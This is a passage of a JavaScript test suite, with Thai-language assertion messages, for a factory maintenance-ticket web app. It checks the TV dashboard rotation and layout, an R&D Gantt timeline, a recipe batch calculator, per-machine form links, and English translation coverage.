  const S3 = load(ctx, ["tvStatusTiles", "tvMonthStats"], "tvMonthStats(3)");
  assert.ok(h3.includes("<h2>เดือน (" + S3.months[3].label + ")") && !h3.includes("<h2>เดือนนี้"), "เดือนที่ไม่ใช่ปัจจุบัน: ชื่อแผง 'เดือน (ชื่อ)'");
  assert.ok(h3.includes('class="tvm-mg tvm-sel" tabindex="0" data-tvmon="3"') && (h3.match(/tvm-sel/g) || []).length === 1, "เดือนที่เลือกไฮไลต์เพียงแท่งเดียว");
  assert.ok(new RegExp('<div class="tvm-st"><b>' + S3.months[3].opened + '</b>').test(h3) && h3.includes("<span>A</span><b>1</b>"), "ตัวเลขแผงขวาเป็นของเดือนที่เลือก");
  assert.deepStrictEqual(["wait", "repair", "out", "verify"].map((k) => +new RegExp('tvh-' + k + '"[^>]*><span class="tvh-lab">[^<]*</span><b class="tvh-num">(\\d+)</b>').exec(h3)[1]), [1, 1, 1, 0], "การ์ดสถานะไม่เปลี่ยนตามเดือน");
  ctx.TV.selM = 5;
  // รีโมต: ลงจากการ์ด = แท่งเดือนนี้ · ซ้าย/ขวา = เปลี่ยนเดือน (สุดขอบอยู่เฉย) · โฟกัส = เลือก (ไม่ต้องกด OK)
  assert.ok(/dataset\.tvtile !== undefined && dir === "Down"[\s\S]{0,200}data-tvmon="5"/.test(app), "ลงจากการ์ดสถานะ = แท่งเดือนปัจจุบัน");
  assert.ok(/dataset\.tvmon !== undefined && \(dir === "Left" \|\| dir === "Right"\)[\s\S]{0,260}return true;/.test(app), "ซ้าย/ขวาบนแท่ง = เปลี่ยนเดือน สุดขอบไม่กระโดดไปเมนู");
  assert.ok(/addEventListener\("focusin", \(e\) => \{ const m = e\.target\.closest && e\.target\.closest\("\[data-tvmon\]"\); if \(m\) tvSelMonth\(\+m\.dataset\.tvmon\); \}\)/.test(app), "โฟกัสแท่ง = เลือกเดือน");
  assert.ok(/if \(name !== TV\.screen\) \{ TV\.hPage = 0; TV\.selM = 5; \}/.test(app), "เปลี่ยนหน้าจอแล้วกลับไปเดือนนี้");
  ctx.TV.okAt = 0;
  h = load(ctx, ["tvStatusTiles", "tvMonthStats", "tvBoardHtml"], "tvBoardHtml()");
  assert.ok(h.includes("กำลังโหลดข้อมูล") && !h.includes("tvm-chart") && !/tvh-num">\d/.test(h), "ข้อมูลยังไม่มา = กำลังโหลด ไม่แสดงเลข 0");

  // เมนูล็อกหน้า (OK เลือก = ล็อก · OK ซ้ำ = หมุนอัตโนมัติ)
  const calls = [];
  const mctx = vm.createContext({ TV: { screen: "home", locked: false, hFilter: "x", last: 0, rotAt: 0 }, tvSetScreen: (n, u) => { calls.push([n, u]); mctx.TV.screen = n; }, tvSyncFoot: () => {}, Date: { now: () => 777 } });
  vm.runInContext(pickFn("tvPickTab"), mctx);
  const pick = (n) => { vm.runInContext('tvPickTab("' + n + '")', mctx); return [mctx.TV.locked, mctx.TV.screen]; };
  assert.deepStrictEqual(pick("home"), [true, "home"], "OK ที่เมนูของหน้าปัจจุบันตอนหมุนอัตโนมัติ = ล็อก");
  assert.deepStrictEqual(pick("home"), [false, "home"], "OK ซ้ำที่เมนูที่ล็อกอยู่ = กลับไปหมุนอัตโนมัติ");
  assert.deepStrictEqual(pick("tickets"), [true, "tickets"], "OK ที่เมนูอื่น = ไปหน้านั้นแล้วล็อก");
  assert.deepStrictEqual(calls, [["tickets", true]], "เปลี่ยนหน้าด้วยรีโมตเพิ่มรายการประวัติ (Back ย้อนได้)");
  assert.strictEqual(mctx.TV.hFilter, "", "เปลี่ยนเมนูแล้วล้างตัวกรอง");
  assert.ok(mctx.TV.last === 777 && mctx.TV.rotAt === 777, "กดแล้วนับเวลาว่าง 60 วิใหม่");
  assert.ok(!/addEventListener\("focusin"/.test(app.slice(app.indexOf("function tvBuildTabs"), app.indexOf("function tvBuildTabs") + 1500)), "โฟกัสเมนูไม่เปลี่ยนหน้าเอง — ต้องกด OK");

  // นาฬิกาหมุนหน้า/พลิกหน้ารายการ: ล็อกแล้วไม่ขยับ · กดรีโมตแล้วหยุด 30 วิ · ว่าง 60 วิ แล้วหน้าละ 30 วิ
  const ev = [];
  let T0 = 1e9;
  const tick = (tv, extra) => { ev.length = 0; const c = vm.createContext(Object.assign({ TV: Object.assign({ screen: "home", locked: false, hPages: 1, hPage: 0, pageAt: 0, last: 0, rotAt: 0 }, tv), TV_HFLIP_MS: 12000, TV_PAUSE_MS: 30000, ME: null, isTV: () => true,
    $: () => null, tvStatus: () => {}, tvAnyOpen: () => false, tvPage: (s, m) => ev.push("page" + s + m), tvNextTab: () => ev.push("next"), Date: { now: () => T0 } }, extra));
    vm.runInContext(pickFn("tvTick"), c); vm.runInContext("tvTick()", c); return ev.slice(); };
  assert.deepStrictEqual(tick({ locked: true, screen: "tickets", hPages: 3, last: 0 }), [], "ล็อกหน้า = ไม่พลิกหน้า ไม่เปลี่ยนหน้าจอ");
  assert.deepStrictEqual(tick({ screen: "tickets", hPages: 3, last: T0 - 5000 }), [], "เพิ่งกดรีโมต (<30 วิ) = ไม่พลิกหน้า");
  assert.deepStrictEqual(tick({ screen: "tickets", hPages: 3, hPage: 0, last: T0 - 40000, pageAt: T0 - 13000, rotAt: T0 - 99999 }), ["page1auto"], "ว่างเกิน 30 วิ: พลิกหน้ารายการเอง (ไม่แย่งโฟกัส) และยังไม่ย้ายหน้าจอจนกว่าจะครบทุกหน้า");
  assert.deepStrictEqual(tick({ screen: "tickets", hPages: 3, hPage: 2, last: T0 - 70000, pageAt: T0 - 1000, rotAt: T0 - 99999 }), ["next"], "ถึงหน้าสุดท้ายและว่างเกิน 60 วิ = ย้ายหน้าจอ");
  assert.deepStrictEqual(tick({ screen: "home", last: T0 - 61000, rotAt: T0 - 31000 }), ["next"], "ว่าง 60 วิ แล้วเปลี่ยนหน้า");
  assert.deepStrictEqual(tick({ screen: "home", last: T0 - 61000, rotAt: T0 - 10000 }), [], "หน้าละ 30 วิ");
  assert.deepStrictEqual(tick({ screen: "home", last: T0 - 30000, rotAt: 0 }), [], "ยังไม่ว่างครบ 60 วิ");
  assert.deepStrictEqual(tick({ screen: "home", last: 0, rotAt: 0 }, { tvAnyOpen: () => true }), [], "เปิดรายละเอียดอยู่ไม่หมุน");

  // R&D ไทม์ไลน์
  const ymd = (ms) => new Date(ms).toISOString().slice(0, 10);
  const RD = { data: { today: ymd(now), projects: [
    { "รหัสโปรเจค": "P1", "ชื่อโปรเจค": "สูตร <b>ใหม่</b>", "ผู้รับผิดชอบ": "ทีม 1", "วันเริ่ม": ymd(now - 30 * DAY), "กำหนดเสร็จ": ymd(now + 60 * DAY), "สถานะ": "กำลังทำ" },
    { "รหัสโปรเจค": "P2", "ชื่อโปรเจค": "ยกเลิกแล้ว", "ผู้รับผิดชอบ": "-", "วันเริ่ม": ymd(now - 30 * DAY), "กำหนดเสร็จ": ymd(now + 10 * DAY), "สถานะ": "ยกเลิก" },
    { "รหัสโปรเจค": "P3", "ชื่อโปรเจค": "เก่ามาก", "ผู้รับผิดชอบ": "-", "วันเริ่ม": "2020-01-01", "กำหนดเสร็จ": "2020-06-01", "สถานะ": "เสร็จ" },
    { "รหัสโปรเจค": "P4", "ชื่อโปรเจค": "ยังไม่กำหนดวัน", "ผู้รับผิดชอบ": "", "วันเริ่ม": "", "กำหนดเสร็จ": "", "สถานะ": "วางแผน" },
    { "รหัสโปรเจค": "P5", "ชื่อโปรเจค": "เสร็จเมื่อเดือนก่อน", "ผู้รับผิดชอบ": "ช่าง", "วันเริ่ม": ymd(now - 60 * DAY), "กำหนดเสร็จ": ymd(now - 5 * DAY), "สถานะ": "เสร็จ" }],
    tasks: [{ "รหัสโปรเจค": "P1", "กำหนดเสร็จ": ymd(now + 20 * DAY), "ความคืบหน้า (%)": 40 }, { "รหัสโปรเจค": "P1", "กำหนดเสร็จ": ymd(now + 40 * DAY), "ความคืบหน้า (%)": 60 }, { "รหัสโปรเจค": "P1", "กำหนดเสร็จ": "2020-01-01", "ความคืบหน้า (%)": 50 }],
    labs: [{ "รหัสโปรเจค": "P1", "สถานะ": "ส่งแล้ว", "กำหนดผล": ymd(now + 5 * DAY), "รหัสตัวอย่าง": "L1", "Lab": "ห้อง Lab", "รายการทดสอบ": "แรงดึง" }, { "รหัสโปรเจค": "P1", "สถานะ": "ได้ผลแล้ว", "กำหนดผล": ymd(now + 6 * DAY), "รหัสตัวอย่าง": "L2" }] } };
  const rctx = mkCtx({ RD });
  const gh = vm.runInContext([pickConst("tvHead").replace("const ", "var "), pickConst("TV_RP").replace("const ", "var "), pickFn("rdProgress"), pickFn("tvRdHtml")].join("\n") + "\ntvRdHtml()", rctx);
  assert.deepStrictEqual([...gh.matchAll(/data-tvnm="([^"]+)"/g)].map((m) => m[1]), ["P5", "P1", "P4"], "แถวต่อโปรเจกต์: เรียงตามวันเริ่ม · ตัดโปรเจกต์ที่ยกเลิก/พ้นช่วง 6 เดือน · ไม่มีวันที่ไว้ท้าย");
  assert.strictEqual((gh.match(/class="tvg-bar"/g) || []).length, 2, "มีแท่งเฉพาะโปรเจกต์ที่มีวันที่ (P4 ขึ้นข้อความ ไม่มีแท่ง)");
  assert.ok(gh.includes("ยังไม่กำหนดวัน") && gh.includes('<b style="width:50%">') && gh.includes('<b style="width:100%">'), "ความคืบหน้า = เฉลี่ยงานย่อย (40+60+50)/3 = 50% · โปรเจกต์ที่เสร็จ 100%");
  assert.ok(gh.includes("--c:#38BDF8") && gh.includes("--c:#22C55E") && gh.includes("กำลังพัฒนา") && gh.includes("เสร็จแล้ว"), "สีแท่งตามระยะ (กำลังพัฒนา #38BDF8 · เสร็จแล้ว #22C55E)");
  assert.strictEqual((gh.match(/class="tvg-ms"/g) || []).length, 3, "◆ จุดตรวจ = กำหนดงานย่อยที่อยู่ในช่วง (2) + กำหนดผล Lab ที่ส่งแล้ว (1) · งานย่อยปี 2020 ไม่ขึ้น");
  assert.ok(/tvg-today"/.test(gh) && gh.includes("tvg-today-l") && (gh.match(/class="tvg-mg"/g) || []).length >= 6 && gh.includes('tabindex="0"'), "เส้นวันนี้ + ป้าย · เส้นแบ่งเดือน · ชื่อโปรเจกต์โฟกัสได้ (ลูกศรขึ้นลง)");
  assert.ok(!gh.includes("<b>ใหม่</b>") && gh.includes("&lt;b>ใหม่"), "ชื่อโปรเจกต์ผ่าน esc()");
  assert.ok(gh.includes("ห้อง Lab") && !gh.includes("L2"), "ท้ายหน้ามีรายการรอผล Lab (เฉพาะที่ส่งแล้ว)");
  assert.ok(!/canvas|<svg|Chart\(/.test(pickFn("tvRdHtml")), "ไทม์ไลน์ใช้ CSS ล้วน ไม่ใช้ canvas/SVG/ไลบรารีกราฟ");

  // ── ความเร็วบนทีวี: ใบงานตัดให้เล็ก · เรียกเดียวจบ · ไม่บล็อกการวาด ──
  {
    const src = code.match(/var TV_SLIM_KEEP = [^\n]*\n/)[0] + code.match(/function tvSlim_\(rows\) \{[\s\S]*?\n\}\n/)[0];
    const slim = vm.runInNewContext(src + "\ntvSlim_", { STATUS_DONE: "ซ่อมเสร็จสมบูรณ์", STATUS_CANCEL: "ยกเลิก", Date, String });
    const keep = vm.runInNewContext(src + "\nTV_SLIM_KEEP", {});
    const at = (d) => new Date(Date.now() - d * 864e5).toISOString();
    const full = (id, status, extra) => Object.assign({ ticket_id: id, status, description: "รายละเอียดยาว", cost: 999, cost_items: "x", image_url: "http://x", created_at: at(100), machine_name: "M", machine_down: "หยุดเดิน", priority: "ด่วน", due_at: at(90), started_at: at(99), repair_minutes: 30, assignee: "ก" }, extra);
    const out = JSON.parse(JSON.stringify(slim([
      full("OPEN-OLD", "รอซ่อม", {}),                                                 // เปิดค้างมานาน = ต้องครบ (แสดงบนทีวี)
      full("DONE-NEW", "ซ่อมเสร็จสมบูรณ์", { completed_at: at(10) }),                 // ปิดไม่นาน = ต้องครบ (แสดงในรายการ "เสร็จ 30 วัน")
      full("DONE-OLD", "ซ่อมเสร็จสมบูรณ์", { completed_at: at(60) }),                 // ปิดนานแล้ว = เหลือเฉพาะช่องสถิติ
      full("CANCEL", "ยกเลิก", {}), full("DONE-NODATE", "ซ่อมเสร็จสมบูรณ์", {})])));
    assert.deepStrictEqual(out.map((o) => o.ticket_id), ["OPEN-OLD", "DONE-NEW", "DONE-OLD", "CANCEL", "DONE-NODATE"], "ลำดับ/จำนวนเท่าเดิม");
    assert.ok(out[0].description && out[0].assignee && out[1].description && out[1].cost === 999, "ใบเปิดและใบที่เพิ่งปิดต้องไม่ถูกตัด");
    assert.deepStrictEqual(Object.keys(out[2]).sort(), JSON.parse(JSON.stringify(keep)).sort(), "ใบปิดเก่าเหลือเฉพาะช่องสถิติ");
    assert.ok(!("description" in out[2]) && out[2].cost === 999 && !("image_url" in out[2]) && !("cost_items" in out[2]) && !("assignee" in out[3]), "ตัดข้อความยาว/ค่าใช้จ่าย/รูปออก");
    assert.ok(!("description" in out[3]) && "description" in out[4], "ใบยกเลิกถูกตัด · ใบปิดที่ไม่มีวันปิดไม่ถูกตัด (ไม่เดา)");
    ["status", "created_at", "completed_at", "started_at", "repair_minutes", "machine_name", "machine_down", "cost"].forEach((k) => assert.ok(JSON.parse(JSON.stringify(keep)).includes(k), "สรุปรายเดือน/ชั่วโมงเครื่องหยุดอ่านช่อง " + k));
    const body = (n) => { const i = code.indexOf("function " + n + "("); return code.slice(i, code.indexOf("\nfunction ", i + 10)); };
    assert.ok(/requireAuth_\(token, undefined, true\)/.test(body("apiTvTickets")) && body("apiTvTickets").includes("tvSlim_("), "apiTvTickets: อ่านอย่างเดียว + ตัดข้อมูล");
    assert.ok(/apiTvLogin\(key\)[\s\S]*apiGetConfig\(login\.token\)[\s\S]*apiTvTickets\(login\.token\)/.test(body("apiTvStart")), "apiTvStart = แลกคีย์ (ตรวจคีย์ตามเดิมทุกอย่าง) + ทะเบียน + ใบงาน ในรอบเดียว");
    assert.ok(/if \(TV_URL && TV_LINKKEY && await tvStart\(\)\) return;/.test(app) && /await gs\("apiTvStart", TV_LINKKEY\)/.test(app), "init ทีวีเปิดด้วยลิงก์ = เรียกเดียวจบ (ล้มเหลวถอยทางเดิม)");
    const poll = app.match(/async function tvPoll\(\) \{[\s\S]*?\n\}\n/)[0];
    assert.ok(poll.includes('gs("apiTvTickets", getToken())') && !poll.includes("apiGetTickets") && !/\bsave\(\)/.test(poll), "โพลล์ทีวีใช้ apiTvTickets (ก้อนเล็ก) ไม่เขียนลงเครื่อง");
    assert.ok(/function save\(\) \{\n  if \(TV_URL\) return;/.test(app), "ทีวีไม่เขียนใบงานลง localStorage");
    assert.ok(/if \(!TV_URL\) showSubTab\("overview"\);/.test(app), "ทีวีไม่วาด Dashboard ที่ซ่อนอยู่");
    assert.ok(!/<link[^>]*fonts\.(googleapis|gstatic)/.test(idx) && idx.includes('document.body.dataset.tv === "1"') && idx.includes("https:\\/\\/fonts.googleapis.com"), "ฟอนต์เว็บโหลดหลังหน้าขึ้น ไม่บล็อกการวาด และไม่โหลดบนทีวี (ไม่มี // ติดกันในสตริง)");
    assert.ok(/html\.tv-mode body \{ font-family: "Noto Sans Thai"/.test(css), "ทีวีใช้ฟอนต์ระบบ");
    assert.ok(app.includes("TV.boot.data = Math.round(performance.now() - t1)") && app.includes("เปิดหน้า "), "ท้ายจอทีวีโชว์เวลาเปิดหน้า/ดึงข้อมูล (ไว้วัดบนทีวีจริง)");
  }

  // ความกว้างจอ/การโหลด/แถบท้ายจอ
  assert.ok(code.includes("t.tvFlag === '1' ? 'width=1920' : 'width=device-width, initial-scale=1'"), "meta viewport กว้าง 1920 เฉพาะ ?tv=1 (ห้ามมี initial-scale)");
  assert.ok(!/width=1920[^']*initial-scale/.test(code));
  assert.ok(/if \(TV_URL\) \{ paintTvBoard\(\); return; \}/.test(app), "โหมดทีวี render() วาดเฉพาะหน้าจอทีวี");
  assert.ok(/if \(TV_URL\) \{[^}]*await Promise\.all\(\[loadConfig\(\), refresh\(\)\]\);[^}]*return;/.test(app), "ทีวีโหลดทะเบียนเครื่อง + ใบงานคู่ขนาน ไม่โหลดชุดที่ไม่ใช้");
  assert.ok(app.includes('TV.okAt ? tt("● ออนไลน์ · อัปเดต "') && app.includes('tt("○ กำลังโหลดข้อมูล…"'), "สถานะท้ายจอ: กำลังโหลด → ออนไลน์/ออฟไลน์");
  assert.ok(!/tvRotBtn|tvSyncBar|TV\.rotate/.test(app + idx + css), "ไม่มีปุ่มลอยหมุนหน้าแล้ว (ใช้การล็อกหน้าจากเมนู)");
  // ขนาด: เมนู 5 ปุ่มเท่ากัน คอลัมน์/ช่องว่างเดียวกับการ์ดสถานะ · แถว 84px · ตัวอักษร ≥ 24px
  const rule = (sel) => (tvCss.match(new RegExp("(?:^|\\n)" + sel.replace(/[.*+?^${}()|[\]\\]/g, "\\$&") + " \\{([^}]*)\\}")) || [])[1] || "";
  assert.ok(/grid-template-columns: repeat\(5, 1fr\); gap: 0\.857rem/.test(rule(".tv-tabrow")) && /grid-template-columns: repeat\(5, 1fr\); gap: 0\.857rem/.test(rule(".tvh-tiles")), "เมนูกับการ์ดสถานะใช้ 5 คอลัมน์/ช่องว่าง 24px เดียวกัน");
  assert.ok(/height: 2\.571rem/.test(rule(".tv-tab")) && /height: 3rem/.test(rule(".tvh-row")), "ปุ่มเมนูสูง 72px · แถวรายการสูง 84px");
  assert.ok(/grid-template-columns: 8\.214rem 10\.714rem 1fr 10\.357rem 7\.5rem 4\.286rem/.test(rule(".tvh-row")), "คอลัมน์แถว ID 230 · เครื่อง 300 · ปัญหา 1fr · สถานะ 290 · ผู้รับผิดชอบ 210 · วัน 120");
  assert.ok(!/blur\(|@font-face|glow/.test(tvCss.replace(/\/\*[\s\S]*?\*\//g, "").replace(/backdrop-filter: none[^;]*;/g, "")), "ทีวีอ่อน: ไม่มี blur/glow/ฟอนต์เว็บ");
  const small = []; tvCss.replace(/\/\*[\s\S]*?\*\//g, "").split("}").forEach((r) => { const m = /font-size: ([\d.]+)rem/.exec(r); if (m && +m[1] < 0.85 && r.split("{")[0].trim() !== ".tv-brand small") small.push(r.split("{")[0].trim() + " " + m[1]); });
  assert.deepStrictEqual(small, [], "ตัวหนังสือบนทีวีต้อง ≥ 24px (ยกเว้นตัวหนังสือเล็กในโลโก้)");
  assert.ok(/body\.tv-mode \.tv-only \{[^}]*bottom: 0/.test(tvCss) && /\.tv-tabs \{ display: block; padding: 1\.714rem 1\.714rem 0\.786rem/.test(tvCss), "ขอบปลอดภัย 48px · แถบท้ายจอเป็นแถวล่างสุด ไม่ลอยทับรายการ");
}

// ═══ R&D Hub ฝั่งหน้าเว็บ: Gantt · เครื่องคำนวณสูตร · การผูกเมนู/กระดิ่ง ═══
{
  const app = fs.readFileSync("gas/app.html", "utf8"), idx = fs.readFileSync("gas/index.html", "utf8");
  const pick = (name) => app.match(new RegExp("function " + name + "\\([\\s\\S]*?\\n\\}\\n"))[0];
  const { ganttLayout, recipeCalc } = vm.runInNewContext("(function(){" + pick("ganttLayout") + pick("recipeCalc") + "return {ganttLayout, recipeCalc};})()");
  const J = (o) => JSON.parse(JSON.stringify(o));
  const near = (a, b, e) => assert.ok(Math.abs(a - b) <= (e || 1e-9), a + " != " + b);

  // เครื่องคำนวณ: phr → % → กก.
  let r = J(recipeCalc({ mode: "phr", batchKg: 25, lines: [{ name: "A", value: "100" }, { name: "B", value: 50 }, { name: "C", value: "3" }, { name: "ว่าง", value: "" }] }));
  assert.ok(r.ok);
  assert.strictEqual(r.rows.length, 3, "แถวว่างข้าม");
  near(r.totalPhr, 153); near(r.rows.reduce((a, x) => a + x.kg, 0), 25); near(r.rows.reduce((a, x) => a + x.pct, 0), 100); near(r.rows[0].pct, 100 / 153 * 100);
  assert.strictEqual(J(recipeCalc({ mode: "phr", lines: [{ name: "A", value: 1 }] })).rows[0].kg, null, "ไม่ใส่แบตช์ = ไม่มี กก.");
  // กก. จริง → phr (ฐาน 100) และปรับสเกล
  r = J(recipeCalc({ mode: "kg", lines: [{ name: "PVC", value: 20 }, { name: "CaCO3", value: 10 }] }));
  near(r.rows[0].phr, 100); near(r.rows[1].phr, 50); near(r.totalKg, 30);
  r = J(recipeCalc({ mode: "kg", batchKg: 60, baseIndex: 1, lines: [{ name: "PVC", value: 20 }, { name: "CaCO3", value: 10 }] }));
  near(r.rows[1].phr, 100); near(r.rows[0].phr, 200); near(r.rows[0].kg, 40); near(r.totalKg, 60);
  // ข้อผิดพลาด
  assert.match(recipeCalc({ mode: "phr", lines: [{ name: "x", value: "1" }, { name: "y", value: "-2" }] }).error, /แถวที่ 2/);
  assert.match(recipeCalc({ mode: "phr", lines: [{ name: "x", value: "abc" }] }).error, /แถวที่ 1/);
  assert.strictEqual(recipeCalc({ mode: "phr", lines: [] }).ok, false);
  assert.strictEqual(recipeCalc({ mode: "phr", lines: [{ value: 0 }] }).ok, false);
  assert.match(recipeCalc({ mode: "kg", baseIndex: 2, lines: [{ value: 5 }, { value: 5 }, { value: "" }] }).error, /ฐาน/, "แถวฐานที่ว่างต้องไม่เดา");
  assert.strictEqual(recipeCalc({ mode: "kg", baseIndex: 0, lines: [{ value: 0 }, { value: 5 }] }).ok, false, "ฐานเป็นศูนย์");

  // Gantt
  let g = J(ganttLayout([{ id: "a", start: "2026-10-01", due: "2026-10-10" }, { id: "b", start: "2026-10-05", due: "2026-10-05" }], { today: "2026-10-07", padDays: 0 }));
  assert.strictEqual(g.min, "2026-10-01"); assert.strictEqual(g.max, "2026-10-10"); assert.strictEqual(g.days, 10);
  near(g.bars[0].leftPct, 0); near(g.bars[0].widthPct, 100); near(g.bars[1].leftPct, 40); near(g.bars[1].widthPct, 10); near(g.todayPct, 60);
  g = J(ganttLayout([{ id: "x", start: "", due: "2026-12-20" }, { id: "y", start: "2026-11-30", due: "" }, { id: "z", start: "", due: "" }, { id: "bad1", start: "2026-02-30", due: "2026-03-01" }, { id: "bad2", start: "2026-05-02", due: "2026-05-01" }], { padDays: 0 }));
  assert.deepStrictEqual([g.skipped, g.invalid], [["z"], ["bad1", "bad2"]]);
  assert.ok(g.bars.find((b) => b.id === "x").noStart && g.bars.find((b) => b.id === "y").noDue && g.bars.every((b) => b.widthPct >= 0.8));
  assert.ok(g.months.some((m) => m.label === "2026-12") && g.todayPct === null, "ข้ามเดือน + ไม่ส่ง today = null");
  g = J(ganttLayout([{ id: "k", start: "2026-12-28", due: "2027-01-03" }], { padDays: 0 }));
  assert.deepStrictEqual(g.months.map((m) => m.label), ["2027-01"]);
  assert.strictEqual(g.days, 7, "ข้ามปี");
  g = J(ganttLayout([], {}));
  assert.deepStrictEqual([g.bars.length, g.days], [0, 0]);
  assert.strictEqual(J(ganttLayout([{ id: "n", start: "2026-10-01", due: "2026-10-02" }], { today: "2026-09-20", padDays: 0 })).todayPct, 0, "วันนี้อยู่ก่อนช่วง = ขยายแกนให้ครอบ");

  // การผูก: เมนูซ่อนไว้ก่อน · ต้องล็อกอิน · กระดิ่ง · ข้อความผู้ใช้ผ่าน esc
  assert.ok(/class="tab-btn hidden" id="navRd"/.test(idx), "เมนู R&D ซ่อนเป็นค่าเริ่มต้น");
  assert.ok(/NEED_LOGIN = \[[^\]]*"rd"/.test(app), "ต้องล็อกอินก่อนเข้า");
  assert.ok(app.includes('gsAuth("apiRdBoard")') && app.includes('gsAuth("apiRdAccess")') && app.includes('gsAuth("apiRdAlerts")') && app.includes("gsAuth(M.api, p)"));
  assert.ok(app.includes('indexOf("rd:") === 0) showTab("rd")'), "กดเตือน R&D ที่กระดิ่งแล้วไปหน้า R&D");
  const mod = app.slice(app.indexOf("const RD = {"), app.indexOf("function bindRd()"));
  const user = mod.match(/\$\{[^}]*\["(ชื่อโปรเจค|ชื่องาน|รายการทดสอบ|ผลโดยย่อ|หมายเหตุ|ผู้รับผิดชอบ|Lab|ผลิตภัณฑ์|ขั้น|ลิงก์รายงาน)"\][^}]*\}/g) || [];
  assert.ok(user.length > 8 && user.every((x) => /esc\(|rdBlock\(|\? ?"-"|^\$\{[^}]*\? `/.test(x) || /\? `<p/.test(x) || /\? `<div/.test(x) || /\? `<a/.test(x) || /rdOverdue|\.some/.test(x)), "ข้อความจากผู้ใช้ต้องผ่าน esc() ก่อนลง HTML: " + user.filter((x) => !/esc\(/.test(x)).join(" | "));
}

// เช็คชีต/พารามิเตอร์ = หัวข้อย่อยของงานเครื่องจักร + ลิงก์ฟอร์มรายเครื่อง
{
  const app = fs.readFileSync("gas/app.html", "utf8"), idx = fs.readFileSync("gas/index.html", "utf8"), css = fs.readFileSync("gas/styles.html", "utf8");
  // แถบหัวข้อย่อยมีครบสามหน้า และไม่มีปุ่มเมนูซ้ายแยกของ check/param
  assert.ok(idx.includes('id="machSubTabs"'), "ต้องมีแถบหัวข้อย่อยงานเครื่องจักร");
  const tabs = app.match(/const MACH_SUB = \[([\s\S]*?)\n\];/)[1];
  ["mlog", "check", "param"].forEach((t) => assert.ok(tabs.includes(`tab: "${t}"`), "หัวข้อย่อยขาด " + t));
  assert.ok(!idx.includes('data-tab="check"') && !idx.includes('data-tab="param"'), "check/param ต้องไม่มีปุ่มเมนูซ้ายของตัวเอง");
  assert.ok(app.includes('showTab(b.dataset.mach)'), "กดหัวข้อย่อยต้องสลับหน้า");
  assert.ok(/#machSubTabs\[hidden\]\s*\{\s*display:\s*none/.test(css), "ซ่อนแถบต้องชนะ display:flex ของ .subtabs");
  // ลิงก์ตั้งรายเครื่องชนะลิงก์กลาง ใช้ตามที่ใส่ ไม่ต่อ ?app=cond
  const src = app.match(/function paramUrlFor\(name\) \{[\s\S]*?\n\}/)[0];
  const mk = (st) => new Function("paramStat", src + "; return paramUrlFor;")(st);
  const f = mk({ formUrl: "https://g.example/exec", links: { "Mixer 1": "https://forms.example/m1" } });
  assert.strictEqual(f("Mixer 1"), "https://forms.example/m1");
  assert.strictEqual(f("Mixer 2"), "https://g.example/exec?app=cond");
  assert.strictEqual(f("Extrusion 3"), "https://g.example/exec");
  assert.strictEqual(mk({ formUrl: "", links: { A: "https://x.example/a" } })("A"), "https://x.example/a", "มีลิงก์รายเครื่องก็ต้องขึ้นปุ่มแม้ไม่มีลิงก์กลาง");
  assert.strictEqual(mk({ formUrl: "" })("A"), "");
  assert.ok(!/paramStat\?\.formUrl\s*\n?\s*\? `<a class="(chip|btn)/.test(app), "ปุ่มบันทึกค่ารายเครื่องห้ามผูกกับลิงก์กลางอย่างเดียว");
  // หน้าตั้งค่าทะเบียนเครื่องมีช่องลิงก์ทั้งสอง ส่งไปกับ payload และ import 10 คอลัมน์
  ["admMCheckUrl", "admMParamUrl"].forEach((id) => assert.ok(app.includes(`"${id}"`) && app.includes(`$("#${id}").value`), "หน้าตั้งค่าขาดช่อง " + id));
  assert.ok(/checkUrl: \$\("#admMCheckUrl"\)\.value, paramUrl: \$\("#admMParamUrl"\)\.value/.test(app));
  assert.ok(app.includes("ลิงก์ฟอร์มเช็คชีต · ลิงก์ฟอร์มพารามิเตอร์"), "คำอธิบายนำเข้าต้องบอกคอลัมน์ลิงก์");
}

/* ═══ ภาษาอังกฤษ (DICT_EN) — ตัวแปลเทียบข้อความตรงตัว ตกหล่นหรือซ้ำคีย์แล้วไม่มีอะไรฟ้อง ═══
   เจอจริง: "ยกเลิก" มีสองคำแปล (Cancel/Cancelled) คีย์หลังทับคีย์แรกเงียบ ๆ ปุ่ม Cancel ของแอดมินเลยขึ้น
   "Cancelled" · และข้อความไทยในหน้า index.html ราวครึ่งหนึ่งไม่มีคำแปลเลย สลับเป็น EN แล้วยังเป็นไทย      */
{
  const app = fs.readFileSync("gas/app.html", "utf8"), idx = fs.readFileSync("gas/index.html", "utf8");
  const L = app.split("\n"), a = L.findIndex((l) => l.startsWith("const DICT_EN = {")), b = L.findIndex((l, i) => i > a && l === "};");
  const body = L.slice(a, b + 1).join("\n");
  const TH = /[฀-๿]/;
  const pairs = [...body.matchAll(/"((?:[^"\\]|\\.)*)"\s*:\s*\n?\s*"((?:[^"\\]|\\.)*)"/g)].map((m) => [JSON.parse('"' + m[1] + '"'), JSON.parse('"' + m[2] + '"')]);
  assert.ok(pairs.length > 900, "อ่านพจนานุกรมไม่ครบ (" + pairs.length + ")");
  const first = {}, clash = [];
  pairs.forEach(([k, v]) => { if (k in first && first[k] !== v) clash.push(k + " → " + first[k] + " | " + v); first[k] = v; });
  assert.deepStrictEqual(clash, [], "คีย์ซ้ำแต่คำแปลไม่ตรงกัน คีย์หลังทับคีย์แรก: " + clash.join(" ; "));
  assert.ok(pairs.every(([k, v]) => v.trim() && (!TH.test(v) || /["“]/.test(k))), "คำแปลอังกฤษห้ามว่างหรือมีไทยปน (ยกเว้นชื่อชีตจริงที่อยู่ในเครื่องหมายคำพูด)");

  // ข้อความไทยที่เขียนตายตัวใน index.html ต้องมีคำแปลทุกก้อน (ตัวแปลยุบช่องว่างซ้ำเป็นช่องเดียวก่อนเทียบ)
  const dec = (t) => t.replace(/&amp;/g, "&").replace(/&lt;/g, "<").replace(/&gt;/g, ">").replace(/&quot;/g, '"').replace(/&nbsp;/g, " ").replace(/&#10;/g, "\n");
  const html = idx.replace(/<script[\s\S]*?<\/script>/g, "").replace(/<style[\s\S]*?<\/style>/g, "").replace(/<!--[\s\S]*?-->/g, "");
  const want = new Set();
  html.replace(/>([^<>]+)</g, (_, t) => { t = dec(t).replace(/\s+/g, " ").trim(); if (TH.test(t)) want.add(t); return _; });
  html.replace(/\b(?:placeholder|title|aria-label)="([^"]+)"/g, (_, t) => { t = dec(t).trim(); if (TH.test(t)) want.add(t); return _; });
  const miss = [...want].filter((t) => !(t in first));
  assert.deepStrictEqual(miss, [], "ข้อความไทยใน index.html ที่ยังไม่มีคำแปล: " + miss.slice(0, 5).join(" | "));

